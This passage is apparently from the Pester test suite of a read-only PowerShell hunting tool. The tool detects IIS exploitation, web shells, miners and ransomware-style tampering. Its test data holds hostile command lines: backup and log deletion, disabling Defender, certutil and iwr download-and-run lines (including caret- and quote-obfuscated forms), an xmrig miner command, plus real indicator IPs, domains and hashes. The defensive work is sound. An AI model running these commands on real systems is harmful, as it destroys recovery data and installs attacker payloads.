        @{ Cat = 'Shadow copy / backup deletion'; Cmd = 'powershell Disable-ComputerRestore -Drive C:\' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'net stop MSSQLSERVER /y' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'sc.exe stop "SQLSERVERAGENT"' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'taskkill /f /im sqlservr.exe' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'wevtutil cl System' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'powershell Clear-EventLog -LogName Application' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'powershell Set-MpPreference -DisableRealtimeMonitoring $true' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'sc config WinDefend start= disabled' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'powercfg /setactive 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c' }
        @{ Cat = 'Service / log / defence tampering'; Cmd = 'powercfg -s SCHEME_MIN' }
    ) {
        $Cmd -match $Harvest[$Cat] | Should -BeTrue
        $HarvestRuleIds[$Cat] | Should -Be 'NEM-RANSOM-002'
    }
    It 'does not match routine administration: <Cmd>' -ForEach @(
        @{ Cmd = 'vssadmin list shadows' }
        @{ Cmd = 'net stop spooler' }
        @{ Cmd = 'powercfg /list' }
        @{ Cmd = 'wevtutil qe System /c:5' }
        @{ Cmd = 'powershell Get-MpPreference' }
        @{ Cmd = 'wbadmin get versions' }
    ) {
        $Harvest['Shadow copy / backup deletion'] | Should -Not -BeNullOrEmpty
        $Cmd -match $Harvest['Shadow copy / backup deletion'] | Should -BeFalse
        $Cmd -match $Harvest['Service / log / defence tampering'] | Should -BeFalse
    }
    It 'rates shadow copy deletion High from any parent, tampering High only from the web server' {
        Get-HarvestSeverity 'Shadow copy / backup deletion' $false | Should -Be 'High'
        Get-HarvestSeverity 'Service / log / defence tampering' $false | Should -Be 'Medium'
        Get-HarvestSeverity 'Service / log / defence tampering' $true | Should -Be 'High'
    }
    It 'rates cleared event logs: <Case>' -ForEach @(
        @{ Case = 'one log cleared'; Sev = 'Medium'; Clears = @(@{ Time = [datetime]'2026-12-10 16:01'; Log = 'Application' }) }
        @{ Case = 'two logs within minutes'; Sev = 'High'; Clears = @(@{ Time = [datetime]'2026-12-10 16:01'; Log = 'System' }, @{ Time = [datetime]'2026-12-10 16:04'; Log = 'Application' }) }
        @{ Case = 'the same log twice'; Sev = 'Medium'; Clears = @(@{ Time = [datetime]'2026-12-10 16:01'; Log = 'System' }, @{ Time = [datetime]'2026-12-10 16:02'; Log = 'System' }) }
        @{ Case = 'two logs hours apart'; Sev = 'Medium'; Clears = @(@{ Time = [datetime]'2026-12-10 09:00'; Log = 'System' }, @{ Time = [datetime]'2026-12-10 16:00'; Log = 'Application' }) }
    ) {
        Get-LogClearSeverity @($Clears | ForEach-Object { [pscustomobject]$_ }) | Should -Be $Sev
    }
    It 'recognises SQL Server starting a shell (xp_cmdshell): <Image> under <Parent> is <Hit>' -ForEach @(
        @{ Parent = 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\Binn\sqlservr.exe'; Image = 'C:\Windows\System32\cmd.exe'; Hit = $true }
        @{ Parent = 'C:\Program Files\Microsoft SQL Server\MSSQL16.SQLEXPRESS\MSSQL\Binn\sqlservr.exe'; Image = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Hit = $true }
        @{ Parent = 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\Binn\sqlservr.exe'; Image = 'C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\Binn\sqlceip.exe'; Hit = $false }
        @{ Parent = 'C:\Windows\System32\inetsrv\w3wp.exe'; Image = 'C:\Windows\System32\cmd.exe'; Hit = $false }
    ) {
        Test-SqlShellChild $Parent $Image | Should -Be $Hit
    }
    It 'recognises a risky SQL Server option being switched on: <Text> is <Hit>' -ForEach @(
        @{ Text = "Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install."; Hit = $true }
        @{ Text = "Configuration option 'Ole Automation Procedures' changed from 0 to 1. Run the RECONFIGURE statement to install."; Hit = $true }
        @{ Text = "Configuration option 'xp_cmdshell' changed from 1 to 0. Run the RECONFIGURE statement to install."; Hit = $false }
        @{ Text = "Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install."; Hit = $false }
    ) {
        Test-SqlRiskyOption $Text | Should -Be $Hit
    }
}

Describe 'Network indicators and hashes (NEM-NET-001, NEM-HASH-001)' {
    It 'rates <Text> as <Sev>/<Conf>' -ForEach @(
        @{ Text = 'w3wp.exe -> 64.176.59.221:443';          Sev = 'High';   Conf = 'Moderate' }
        @{ Text = 'powershell.exe -> proxy2.plexmex1bcd.tech'; Sev = 'High'; Conf = 'Moderate' }
        @{ Text = 'curl.exe -> filebin.net';                 Sev = 'Medium'; Conf = 'Low' }
    ) {
        $r = Get-NetIocRating $Text
        $r.Severity | Should -Be $Sev
        $r.Confidence | Should -Be $Conf
    }
    It 'carries the N-able indicators' {
        foreach ($ip in '64.176.59.221', '23.94.252.94', '68.164.5.179', '43.163.227.71') { $IocIPs | Should -Contain $ip }
        $IocDomains | Should -Contain 'proxy2.plexmex1bcd.tech'
        foreach ($h in '4f14d3ba90654680292653715e6ce5995b5f5cc7a66a9c7520b3be39ffe5c918', 'b4e7a8e32430b0b23844318ee88e34e5a7c2faa1cb632852d1fb4556fe3ae5c7') { $IocHashes.ContainsKey($h) | Should -BeTrue }
    }
    It 'reports a file whose SHA-256 is listed, as a confirmed artifact' {
        $script:Captured.Clear()
        $p = Join-Path $TestDrive 'svhost.exe'; [IO.File]::WriteAllBytes($p, [byte[]](1..64))
        $h = (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash.ToLower()
        $IocHashes[$h] = 'synthetic test indicator'
        try { Test-FileIoc $p 'temp' } finally { $IocHashes.Remove($h) }
        $Captured.Count | Should -Be 1
        $Captured[0].EvidenceType | Should -Be 'ConfirmedArtifact'
        $Captured[0].RuleId | Should -Be 'NEM-HASH-001'
        $Captured[0].Confidence | Should -Be 'High'
    }
    It 'does not report a file that differs by one byte' {
        $script:Captured.Clear()
        $p = Join-Path $TestDrive 'svhost2.exe'; [IO.File]::WriteAllBytes($p, [byte[]](1..64))
        $h = (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash.ToLower()
        $IocHashes[$h] = 'synthetic test indicator'
        try { [IO.File]::WriteAllBytes($p, [byte[]](@(2) + (2..64))); Test-FileIoc $p 'temp' } finally { $IocHashes.Remove($h) }
        $Captured.Count | Should -Be 0
    }
    It 'does not say a confirmed artifact proves which vulnerability was used' {
        Get-RecommendedAction 'ConfirmedArtifact' | Should -Match 'does not show which vulnerability'
    }
    It 'treats the N-able Run-key value as an indicator name' {
        $RunKeyIocNames | Should -Contain 'WinHealthMonitor'
        $RunKeyIocNames | Should -Contain 'WinComponent'
    }
}

Describe 'Telemetry gaps and report schema (2.1.0)' {
    It 'rates process auditing with <Events> events and <Cl> command lines as <State>' -ForEach @(
        @{ Events = 0;  Cl = 0; State = 'Not configured' }
        @{ Events = 25; Cl = 0; State = 'Not configured' }
        @{ Events = 25; Cl = 3; State = 'Successfully inspected' }
    ) {
        (Get-ProcessAuditState $Events $Cl).State | Should -Be $State
    }
    It 'says that command lines are missing when only they are' {
        (Get-ProcessAuditState 25 0).Detail | Should -Match 'command line'
    }
    It 'treats a missing event log as not available' {
        Get-CoverageStateFromError 'There is not an event log on the localhost computer that matches "Microsoft-Windows-Sysmon/Operational".' | Should -Be 'Not available'
    }
    It 'puts the common columns first, in this exact order' {
        $row = [pscustomobject]@{ Severity = 'High'; Check = 'c'; Detail = 'd'; EvidenceType = 'Context'; Confidence = 'Low'; RuleId = 'NEM-AD-001'; TimestampUTC = ''; SourceFile = ''; SourceLineNumber = ''; SourceIP = ''; HttpMethod = ''; HttpStatus = ''; MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = ''; Host = 'H'; Tool = 'T' }
        $names = @((Get-ReportRows @($row) $true)[0].PSObject.Properties.Name)
        $names[0..7] | Should -Be @('Severity', 'Check', 'Detail', 'Host', 'Tool', 'EvidenceType', 'Confidence', 'RuleId')
    }
    It 'redacts a harvested secret in an exported command line' {
        $row = [pscustomobject]@{ Severity = 'High'; Check = 'Harvest: Stored secrets search'; Detail = 'findstr /si password web.config -> password=Winter2026!'; EvidenceType = 'PotentialDataExfiltration'; Confidence = 'Moderate'; RuleId = ''; TimestampUTC = ''; SourceFile = ''; SourceLineNumber = ''; SourceIP = ''; HttpMethod = ''; HttpStatus = ''; MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = ''; Host = 'H'; Tool = 'T' }
        (Get-ReportRows @($row) $true)[0].Detail | Should -Not -Match 'Winter2026'
    }
}

Describe 'Safety: read-only, offline, bounded regexes' {
    BeforeAll {
        $tokens = $null; $errors = $null
        $script:Ast = [System.Management.Automation.Language.Parser]::ParseInput($Source, [ref]$tokens, [ref]$errors)
        $script:Commands = @($Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true))
        $script:CommandNames = @($Commands | ForEach-Object { $_.GetCommandName() } | Where-Object { $_ } | Sort-Object -Unique)
    }
    It 'calls no network command, except the opt-in -CheckUpdate lookup' {
        $net = 'Invoke-WebRequest', 'Invoke-RestMethod', 'iwr', 'irm', 'curl', 'wget', 'Test-NetConnection', 'Test-Connection', 'Resolve-DnsName', 'Start-BitsTransfer', 'Send-MailMessage', 'Invoke-Command', 'New-PSSession', 'Enter-PSSession'
        $hits = @($Commands | Where-Object { $_.GetCommandName() -in $net })
        $hits.Count | Should -Be 1
        $hits[0].GetCommandName() | Should -Be 'Invoke-RestMethod'
        $fn = $hits[0].Parent; while ($fn -and $fn -isnot [System.Management.Automation.Language.FunctionDefinitionAst]) { $fn = $fn.Parent }
        $fn.Name | Should -Be 'Get-LatestRelease'   # called only under if ($CheckUpdate): see the 2.5.0 version check tests
    }
    It 'creates no network client type' {
        $types = @($Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.TypeExpressionAst] -or $n -is [System.Management.Automation.Language.TypeConstraintAst] }, $true) | ForEach-Object { $_.TypeName.FullName })
        $types += @($Commands | Where-Object { $_.GetCommandName() -eq 'New-Object' } | ForEach-Object { $_.CommandElements[1].Extent.Text })
        foreach ($t in $types) { $t | Should -Not -Match '^(System\.)?Net\.(WebClient|Sockets|Http|WebRequest|HttpWebRequest|Dns)' }
    }
    It 'calls no command that changes the host' {
        foreach ($c in 'Set-ItemProperty', 'New-ItemProperty', 'Remove-Item', 'Remove-ItemProperty', 'Rename-Item', 'Move-Item', 'Copy-Item', 'Clear-Content', 'Stop-Process', 'Stop-Service', 'Set-Service', 'Restart-Service', 'Set-MpPreference', 'Add-MpPreference', 'Register-ScheduledTask', 'Unregister-ScheduledTask', 'Disable-ScheduledTask', 'New-LocalUser', 'Set-Acl', 'Start-Process', 'Invoke-Expression', 'iex', 'Add-Content', 'Out-File') {
            $CommandNames | Should -Not -Contain $c
        }
    }
    It 'writes only into the output folder' {
        foreach ($c in @($Commands | Where-Object { $_.GetCommandName() -in 'New-Item', 'Set-Content', 'Export-Csv' })) {
            $c.Extent.Text | Should -Match '\$OutDir|\$csv|\$jsonPath'
        }
    }
    It 'finishes <Name> on hostile input quickly' -ForEach @(
        @{ Name = 'AD markers';   Rx = { $AdMarkerRx };     In = { '~~' + ('D' * 100000) } }
        @{ Name = 'ARTEX marker'; Rx = { $ArtexMarkerRx };  In = { 'artex-' + ('9' * 100000) + 'x' } }
        @{ Name = 'RAT markers';  Rx = { $RatMarkerRx };    In = { ('x-bot-' * 30000) } }
        @{ Name = 'Vault search'; Rx = { $Harvest['Secret store search (Vault)'] }; In = { 'findstr ' + (' ' * 100000) + 'x' } }
        @{ Name = 'Share access'; Rx = { $Harvest['Domain share access'] };         In = { '\\' + ('a' * 100000) } }
        @{ Name = 'Domain discovery'; Rx = { $Harvest['Domain discovery'] };        In = { 'whoami /groups' + (' a' * 50000) } }
    ) {
        $rx = [regex]::new((& $Rx), 'IgnoreCase', [timespan]::FromSeconds(2))
        { [void]$rx.IsMatch((& $In)) } | Should -Not -Throw
    }
    # A 4688 command line can hold 32,767 characters. A pattern word repeated to that length gives every unbounded
    # ".*" a new start position, which made several patterns take seconds to minutes per event.
    It 'finishes every command pattern on a 32 KB command line made of one repeated word' {
        $words = 'dir ', 'where ', 'type ', 'copy ', 'findstr /si ', 'net user ', 'curl ', 'Invoke-WebRequest ', 'reg save ', 'comsvcs ', 'certutil ', 'appcmd list config ', 'sls '
        $patterns = @{ CmdRegex = $CmdRegex; MachineKeyRx = $MachineKeyRx }
        foreach ($k in $Harvest.Keys) { $patterns["Harvest: $k"] = $Harvest[$k] }
        $slow = foreach ($p in $patterns.Keys) {
            $rx = [regex]::new($patterns[$p], 'IgnoreCase', [timespan]::FromSeconds(2))
            foreach ($w in $words) {
                $in = $w * [math]::Floor(32000 / $w.Length)
                try { [void]$rx.IsMatch($in) } catch [System.Text.RegularExpressions.RegexMatchTimeoutException] { "$p on '$w'" }
            }
        }
        @($slow) | Should -BeNullOrEmpty
    }
}

Describe 'End-to-end run in offline mode' -Skip:($env:OS -ne 'Windows_NT') {
    BeforeAll {
        $script:PsExe = (Get-Process -Id $PID).Path
        $script:E2eHdr = '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status sc-bytes'
        # Runs the real script in a child process over a folder holding one log file; -Lock keeps that file unreadable meanwhile.
        function Invoke-Hunt([string[]]$Lines, [switch]$Lock) {
            $id = [guid]::NewGuid().ToString('N')
            $logs = Join-Path $TestDrive "e2e-logs-$id"; $out = Join-Path $TestDrive "e2e-out-$id"
            New-Item -ItemType Directory -Path $logs | Out-Null
            $log = Join-Path $logs 'u_ex261209.log'
            [System.IO.File]::WriteAllLines($log, [string[]]$Lines)
            $hold = $null
            if ($Lock) { $hold = [IO.FileStream]::new($log, [IO.FileMode]::Open, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None) }
            try {
                & $PsExe -NoProfile -ExecutionPolicy Bypass -File $ScriptPath -LogPath $logs -OnlyIisLogs -ExitCode -OutDir $out -Since '2026-12-01' | Out-Null
                $code = $LASTEXITCODE
            } finally { if ($hold) { $hold.Dispose() } }
            $csv = @(Get-ChildItem -LiteralPath $out -Filter *.csv)
            [pscustomobject]@{ Code = $code; Rows = @(Import-Csv -LiteralPath $csv[0].FullName) }
        }
    }

    It 'reports a calculated-output probe as an attempt (Medium) and exits 1' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:05:00 203.0.113.9 GET /x.aspx p=Response.Write(12345678-1) curl 200 10')
        $r.Code | Should -Be 1
        $hit = @($r.Rows | Where-Object { $_.RuleId -eq 'NEM-HTTP-003' })
        $hit.Count       | Should -Be 1
        $hit[0].Severity | Should -Be 'Medium'
        $hit[0].SourceIP | Should -Be '203.0.113.9'
    }
    It 'exits 3 on clean logs, because the host itself was not inspected' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:00:01 192.0.2.10 GET /index.html - Mozilla 200 300')
        $r.Code | Should -Be 3
        @($r.Rows | Where-Object { $_.Severity -ne 'Info' }).Count | Should -Be 0
    }
    It 'records a log file it could not open as a coverage gap' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:00:01 192.0.2.10 GET /index.html - Mozilla 200 300') -Lock
        $gap = @($r.Rows | Where-Object { $_.Check -like 'Coverage:*' -and $_.Detail -match 'Read failed' -and $_.Detail -match 'u_ex261209\.log' })
        $gap.Count | Should -Be 1
        $gap[0].EvidenceType | Should -Be 'CoverageGap'
    }
}


Describe 'Version' {
    It 'uses one version number in the script and the changelog' {
        $Source -match '(?m)^\$ScriptVersion = ''(\d+\.\d+\.\d+)''' | Should -BeTrue
        $v = [regex]::Escape($Matches[1])
        $Source | Should -Match "Version:\s+$v"
        $Source | Should -Not -Match 'Hunt v\d+\.\d+\.\d+'   # the banner prints the variable, not a second literal
        (Get-Content -LiteralPath (Join-Path $PSScriptRoot '..\CHANGELOG.md') -Raw) | Should -Match "(?m)^## \[$v\]"
    }
}

Describe 'HoneyLabs honeypot report' {
    BeforeAll {
        function Rec([string]$Ua) { [pscustomobject]@{ UriStem = '/'; UriQuery = ''; UserAgent = $Ua; HttpStatus = '200' } }
        function New-HdrLog([string]$Field, [string]$Value) {
            $p = Join-Path $TestDrive ([guid]::NewGuid().ToString('N') + '.log')
            [IO.File]::WriteAllLines($p, [string[]]@("#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status $Field", "2026-12-11 09:00:00 198.51.100.9 GET /index.html - 200 $Value"))
            Get-Item -LiteralPath $p
        }
    }
    BeforeEach { $script:Captured.Clear() }

    It 'carries the payload, C2 and exploit-sender IPs HoneyLabs saw' {
        foreach ($ip in '45.67.86.85', '77.239.124.139', '23.148.180.192', '217.154.63.180', '87.83.64.13', '38.60.125.177', '180.210.220.54', '167.71.76.59', '85.155.15.124', '35.241.105.140') { $IocIPs | Should -Contain $ip }
    }
    It 'carries the dropper, file-host and mining-pool domains' {
        foreach ($d in 'aic2.fuckapt.com', 'files.catbox.moe', 'mine.c3pool.com', 'pool.supportxmr.com') { $IocDomains | Should -Contain $d }
    }
    It 'carries the XMRig and HTTP-module hashes' {
        $IocHashes.ContainsKey('0736c6871a9076b9efedb334fb7786aa34cb0d598667703e3fe680c21e30b925') | Should -BeTrue
        $IocHashes.ContainsKey('ad90a97ca1a0e3dbd12fb7ef43447904982168fc577dbc08fa466fabe97cfe17') | Should -BeTrue
    }
    It 'rates <Text> as <Sev> / <Conf>' -ForEach @(
        @{ Text = 'w3wp.exe -> 167.71.76.59:443'; Sev = 'Medium'; Conf = 'Low' }
        @{ Text = 'dns files.catbox.moe'; Sev = 'Medium'; Conf = 'Low' }
        @{ Text = 'w3wp.exe -> 45.67.86.85:80'; Sev = 'High'; Conf = 'Moderate' }
        @{ Text = 'dns aic2.fuckapt.com'; Sev = 'High'; Conf = 'Moderate' }
        @{ Text = 'svchost.exe -> mine.c3pool.com:443'; Sev = 'High'; Conf = 'Moderate' }
    ) {
        $r = Get-NetIocRating $Text
        $r.Severity | Should -Be $Sev
        $r.Confidence | Should -Be $Conf
    }
    It 'NEM-HTTP-007 flags the tool User-Agent <Ua>' -ForEach @(
        @{ Ua = 'nemesiis-go' }, @{ Ua = 'nemesiis-go/1.0' }, @{ Ua = 'nemesiis-cve-2026-142748-poc' }, @{ Ua = 'nemesiis-9619' }
        @{ Ua = 'Sploitus.agency/1.0' }, @{ Ua = 'NemesIIS-Killworld-Go/1.0' }, @{ Ua = 'Nemesis-Killworld-Go' }
    ) {
        @((Invoke-NemRules (Rec $Ua)).RuleId) | Should -Contain 'NEM-HTTP-007'
    }
    It 'NEM-HTTP-007 stays quiet for <Ua>' -ForEach @(
        @{ Ua = 'NemesisBrowser/2.0' }, @{ Ua = 'Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36' }
    ) {
        @((Invoke-NemRules (Rec $Ua)).RuleId) | Should -Not -Contain 'NEM-HTTP-007'
    }
    It 'reports a logged <Field> header as <Rule>' -ForEach @(
        @{ Field = 'X-C'; Rule = 'NEM-HTTP-011' }, @{ Field = 'cs(X-C)'; Rule = 'NEM-HTTP-011' }, @{ Field = 'X-F'; Rule = 'NEM-HTTP-011' }
        @{ Field = 'cs(X-F)'; Rule = 'NEM-HTTP-011' }, @{ Field = 'X-S'; Rule = 'NEM-HTTP-011' }, @{ Field = 'cs(X-S)'; Rule = 'NEM-HTTP-011' }
        @{ Field = 'X-Implant-Token'; Rule = 'NEM-HTTP-011' }, @{ Field = 'cs(X-Implant-Token)'; Rule = 'NEM-HTTP-011' }
        @{ Field = 'X-NemesIIS'; Rule = 'NEM-HTTP-011' }, @{ Field = 'sc(X-NemesIIS)'; Rule = 'NEM-HTTP-008' }
    ) {
        [void](Invoke-IisLogScan -Files @(New-HdrLog $Field 'k7d2x') -Since ([datetime]'2026-12-01') -Staged @())
        @($Captured | Where-Object RuleId -eq $Rule).Count | Should -Be 1
    }
    It 'NEM-HTTP-008 leaves X-Token alone: applications use that name for their own tokens' {
        [void](Invoke-IisLogScan -Files @(New-HdrLog 'cs(X-Token)' 'abc') -Since ([datetime]'2026-12-01') -Staged @())
        @($Captured | Where-Object RuleId -eq 'NEM-HTTP-008').Count | Should -Be 0
    }
    It 'names <Name> as a suspicious temp file: <Hit>' -ForEach @(
        @{ Name = 'client_console.exe'; Hit = $true }, @{ Name = 'PotatoRun.exe'; Hit = $true }, @{ Name = 'PotatoRun.exe.b64'; Hit = $true }
        @{ Name = 'nem_probe.txt'; Hit = $true }, @{ Name = 'nn.txt'; Hit = $true }, @{ Name = 'nms659634.txt'; Hit = $true }
        @{ Name = 'WebGrease.Ext.dll'; Hit = $true }, @{ Name = 'WebGrease.dll'; Hit = $false }, @{ Name = 'nnn.txt'; Hit = $false }
        @{ Name = 'nms12.txt'; Hit = $false }, @{ Name = 'client_console2.exe'; Hit = $false }
    ) {
        $Name -match $TempNameRegex | Should -Be $Hit
    }
    It 'finds the command marker in <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c echo NMS-a02aad786726,%COMPUTERNAME%,%USERNAME%,%PROCESSOR_ARCHITECTURE%' }
        @{ Cmd = 'cmd /c echo RCEM:[%COMPUTERNAME%] & ver' }
        @{ Cmd = 'cmd /c whoami > %TEMP%\nms659634.txt 2>&1' }
        @{ Cmd = 'cmd /c del /f /q "C:\Windows\TEMP\nem_probe.txt"' }
        @{ Cmd = 'powershell -c "iwr http://203.0.113.5/client_console.exe -OutFile C:\windows\temp\client_console.exe"' }
        @{ Cmd = 'cmd /c certutil -urlcache -split -f http://203.0.113.5:8099/WebGrease.Ext.dll C:\inetpub\wwwroot\bin\WebGrease.Ext.dll' }
        @{ Cmd = 'xmrig.exe -o 203.0.113.5:443 -u 88Qy822SRP82GzmPnGFga8D3sCKm4JkZnFAst46UEeaDaWDhdxQA8mp3G2Z3J2AU5yZmuPR6o4reBDDc2XghR6SASRve2s9 --tls' }
    ) {
        Test-CmdIoc $Cmd | Should -BeTrue
    }
    It 'sees certutil through quotes or carets cmd strips: <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c (c"e""r""t""u""t""i""l" -"u""r""l""c""a""c""h""e" -split -f http://203.0.113.5/a.exe C:\Windows\Temp\a.exe)' }
        @{ Cmd = 'cmd /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.5/a.exe a.exe' }
    ) {
        Test-CmdIoc $Cmd | Should -BeTrue
    }
    It 'leaves ordinary commands alone: <Cmd>' -ForEach @(
        @{ Cmd = 'cmd /c echo NMS-config done' }, @{ Cmd = 'cmd /c type C:\data\nn.txt' }, @{ Cmd = 'cmd /c echo "RCEM" report' }
    ) {
        Test-CmdIoc $Cmd | Should -BeFalse
    }
    It 'counts any potato tool as privilege escalation: <Cmd> is <Hit>' -ForEach @(
        @{ Cmd = 'certutil -f -decode "C:\Windows\TEMP\PotatoRun.exe.b64" "C:\Windows\TEMP\PotatoRun.exe"'; Hit = $true }
        @{ Cmd = 'C:\Windows\TEMP\PotatoRun.exe -cmd "whoami"'; Hit = $true }
        @{ Cmd = 'notepad C:\recipes\potato.docx'; Hit = $false }
    ) {
        $Cmd -match $Harvest['Privilege escalation tools'] | Should -Be $Hit
    }
    It 'finds exploit code in a compiled file: <Text>' -ForEach @(
        @{ Text = 'Response.Write("NEMESIIS-R" & "CE:" & Environment.MachineName)' }
        @{ Text = 'Response.Write("SPLOITUS-RCE:" & tok)' }
        @{ Text = 'GetType("System.AppContextSwitches").GetField("_useLegacyPathHandling", flags).SetValue(Nothing, -1)' }
    ) {
        Test-PocBytes ([Text.Encoding]::ASCII.GetBytes($Text)) | Should -BeTrue
    }
    It 'reports AppContextSwitches reflection in a logged URL' {
        $line = '2026-12-11 10:49:00 10.0.0.5 GET /x/System.AppContextSwitches/_useLegacyPathHandling/default.aspx - 80 - 87.98.227.134 - 500 0 0 15'
        $line | Should -Match $LogPatterns['VB source in the URL'].Rx
    }
    It 'reports a command in the c parameter: <Line> is <Hit>' -ForEach @(
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /x/default.aspx c=whoami+>+%25TEMP%25nms659634.txt+2>&1 80 - 87.83.64.13 - 500 0 0 15'; Hit = $true }
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /x/default.aspx a=1&c=cmd+/c+ipconfig 80 - 203.0.113.5 - 200 0 0 15'; Hit = $true }
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /shop/list.aspx c=network&p=2 80 - 203.0.113.5 - 200 0 0 15'; Hit = $false }
        @{ Line = '2026-12-11 11:04:00 10.0.0.5 GET /a.aspx abc=whoami 80 - 203.0.113.5 - 200 0 0 15'; Hit = $false }
    ) {
        $LogPatterns['Command in parameter c'] | Should -Not -BeNullOrEmpty
        $Line -match $LogPatterns['Command in parameter c'].Rx | Should -Be $Hit
        $LogPatterns['Command in parameter c'].Sev | Should -Be 'Medium'
    }
    It 'treats U+0085 (a Visual Basic line end) like the other line separators: <Case>' -ForEach @(
        @{ Case = 'UTF-8 encoded'; Path = '/x%C2%85y.aspx' }
        @{ Case = '%u encoded'; Path = '/x%u0085y.aspx' }
        @{ Case = 'decoded'; Path = ('/x' + [char]0x85 + 'y.aspx') }
        @{ Case = '%u encoded U+2028'; Path = '/x%u2028y.aspx' }
    ) {
        "2026-12-11 10:00:00 10.0.0.5 GET $Path - 80" | Should -Match $QuoteRx
    }
    It 'does not read a lone %85 (an ellipsis in Windows-1252) as a line separator' {
        '2026-12-11 10:00:00 10.0.0.5 GET /a%85b.aspx - 80' | Should -Not -Match $QuoteRx
    }
    It 'sets HasUnicodeLineSep for an encoded U+0085' {
        (Get-UrlFeatures '/a%C2%85b' '').HasUnicodeLineSep | Should -BeTrue
    }
    It 'counts ..%20/ (a space before the slash) as traversal' {
        (Get-UrlFeatures '/x/..%20/default.aspx' '').HasTraversal | Should -BeTrue
        (Get-UrlFeatures '/a/b..c/d' '').HasTraversal | Should -BeFalse
    }
    It 'recognises the ASP.NET traversal exception (Application 1309): <Hit>' -ForEach @(
        @{ Msg = "Event code: 3005`r`nException message: Cannot use a leading .. to exit above the top directory.`r`nUser host address: 203.0.113.5"; Hit = $true }
        @{ Msg = "Event code: 3005`r`nException message: Object reference not set to an instance of an object."; Hit = $false }
    ) {
        Test-LeadingDotDotError $Msg | Should -Be $Hit
    }
}

Describe 'Hudson Rock: web shell from an exposed operator workspace (NEM-SHELL-001)' {
    # The shell answers with identity=, domain=, user=, machine=, ..., x64proc=, x64os= (Hudson Rock, 2026-12-12).
    It 'finds the reply fields in <Case>' -ForEach @(
        @{ Case = 'ASCII source'; Bytes = [Text.Encoding]::ASCII.GetBytes('Response.Write("identity=" + id + "&proc=w3wp:" + pid + "&x64proc=" + p + "&x64os=" + o)') }
        @{ Case = 'UTF-16 strings in a compiled DLL'; Bytes = [Text.Encoding]::Unicode.GetBytes('x64proc=|x64os=') }
        @{ Case = 'UTF-16 at an odd offset'; Bytes = (@([byte]0) + [Text.Encoding]::Unicode.GetBytes('x64os= ... x64proc=')) }
    ) {
        Test-IdentityShell $Bytes | Should -BeTrue
    }
    It 'needs both fields: <Case>' -ForEach @(
        @{ Case = 'x64proc= alone'; Text = 'var s = "x64proc=" + p;' }
        @{ Case = 'x64os= alone'; Text = 'var s = "x64os=" + o;' }
        @{ Case = 'no equals signs'; Text = 'Environment.Is64BitProcess x64proc x64os' }
        @{ Case = 'an ordinary page'; Text = '<%@ Page Language="C#" %><html><body>Hello</body></html>' }
    ) {
        Test-IdentityShell ([Text.Encoding]::ASCII.GetBytes($Text)) | Should -BeFalse
    }
}

Describe '2.2.2 quick fixes' {
    Context 'Rapid7 corrected one of its IPs on 2026-12-11' {
        It 'matches 67.220.72.79 and no longer the mistyped 67.220.7.79' {
            $IocIPs | Should -Contain '67.220.72.79'
            $IocIPs | Should -Not -Contain '67.220.7.79'
        }
        It 'carries the corrected value in the catalogue' {
            $cat = @((ConvertFrom-Json ([IO.File]::ReadAllText((Join-Path (Split-Path $PSScriptRoot -Parent) 'data\indicators.json')))) | ForEach-Object { $_ })
            @($cat | Where-Object value -eq '67.220.72.79' | Where-Object source_name -eq 'Rapid7').Count | Should -Be 1
            @($cat | Where-Object value -eq '67.220.7.79').Count | Should -Be 0
        }
    }

    Context 'Unicode quotes and separators as %u forms and as mojibake (OffSeq: "IIS can write mojibake")' {
        BeforeAll {
            # UTF-8 bytes read as Windows-1252: the garbled form a pipeline can leave in a log.
            function Get-Mojibake([int]$CodePoint) { [Text.Encoding]::GetEncoding(1252).GetString([Text.Encoding]::UTF8.GetBytes([string][char]$CodePoint)) }
        }
        It 'sees a %u-encoded <Name> in the decoded features' -ForEach @(
            @{ Name = 'left quote';     Stem = '/a%u201cb.aspx'; Prop = 'HasUnicodeQuote' }
            @{ Name = 'right quote';    Stem = '/a%u201Db.aspx'; Prop = 'HasUnicodeQuote' }
            @{ Name = 'fullwidth quote'; Stem = '/a%uff02b.aspx'; Prop = 'HasUnicodeQuote' }
            @{ Name = 'line separator'; Stem = '/a%u2028b.aspx'; Prop = 'HasUnicodeLineSep' }
            @{ Name = 'next line';      Stem = '/a%u0085b.aspx'; Prop = 'HasUnicodeLineSep' }
        ) {
            (Get-UrlFeatures $Stem '').$Prop | Should -BeTrue
        }
        It 'matches mojibake of U+<Hex> in the URL path' -ForEach @(
            @{ Hex = '201C'; Prop = 'HasUnicodeQuote' }
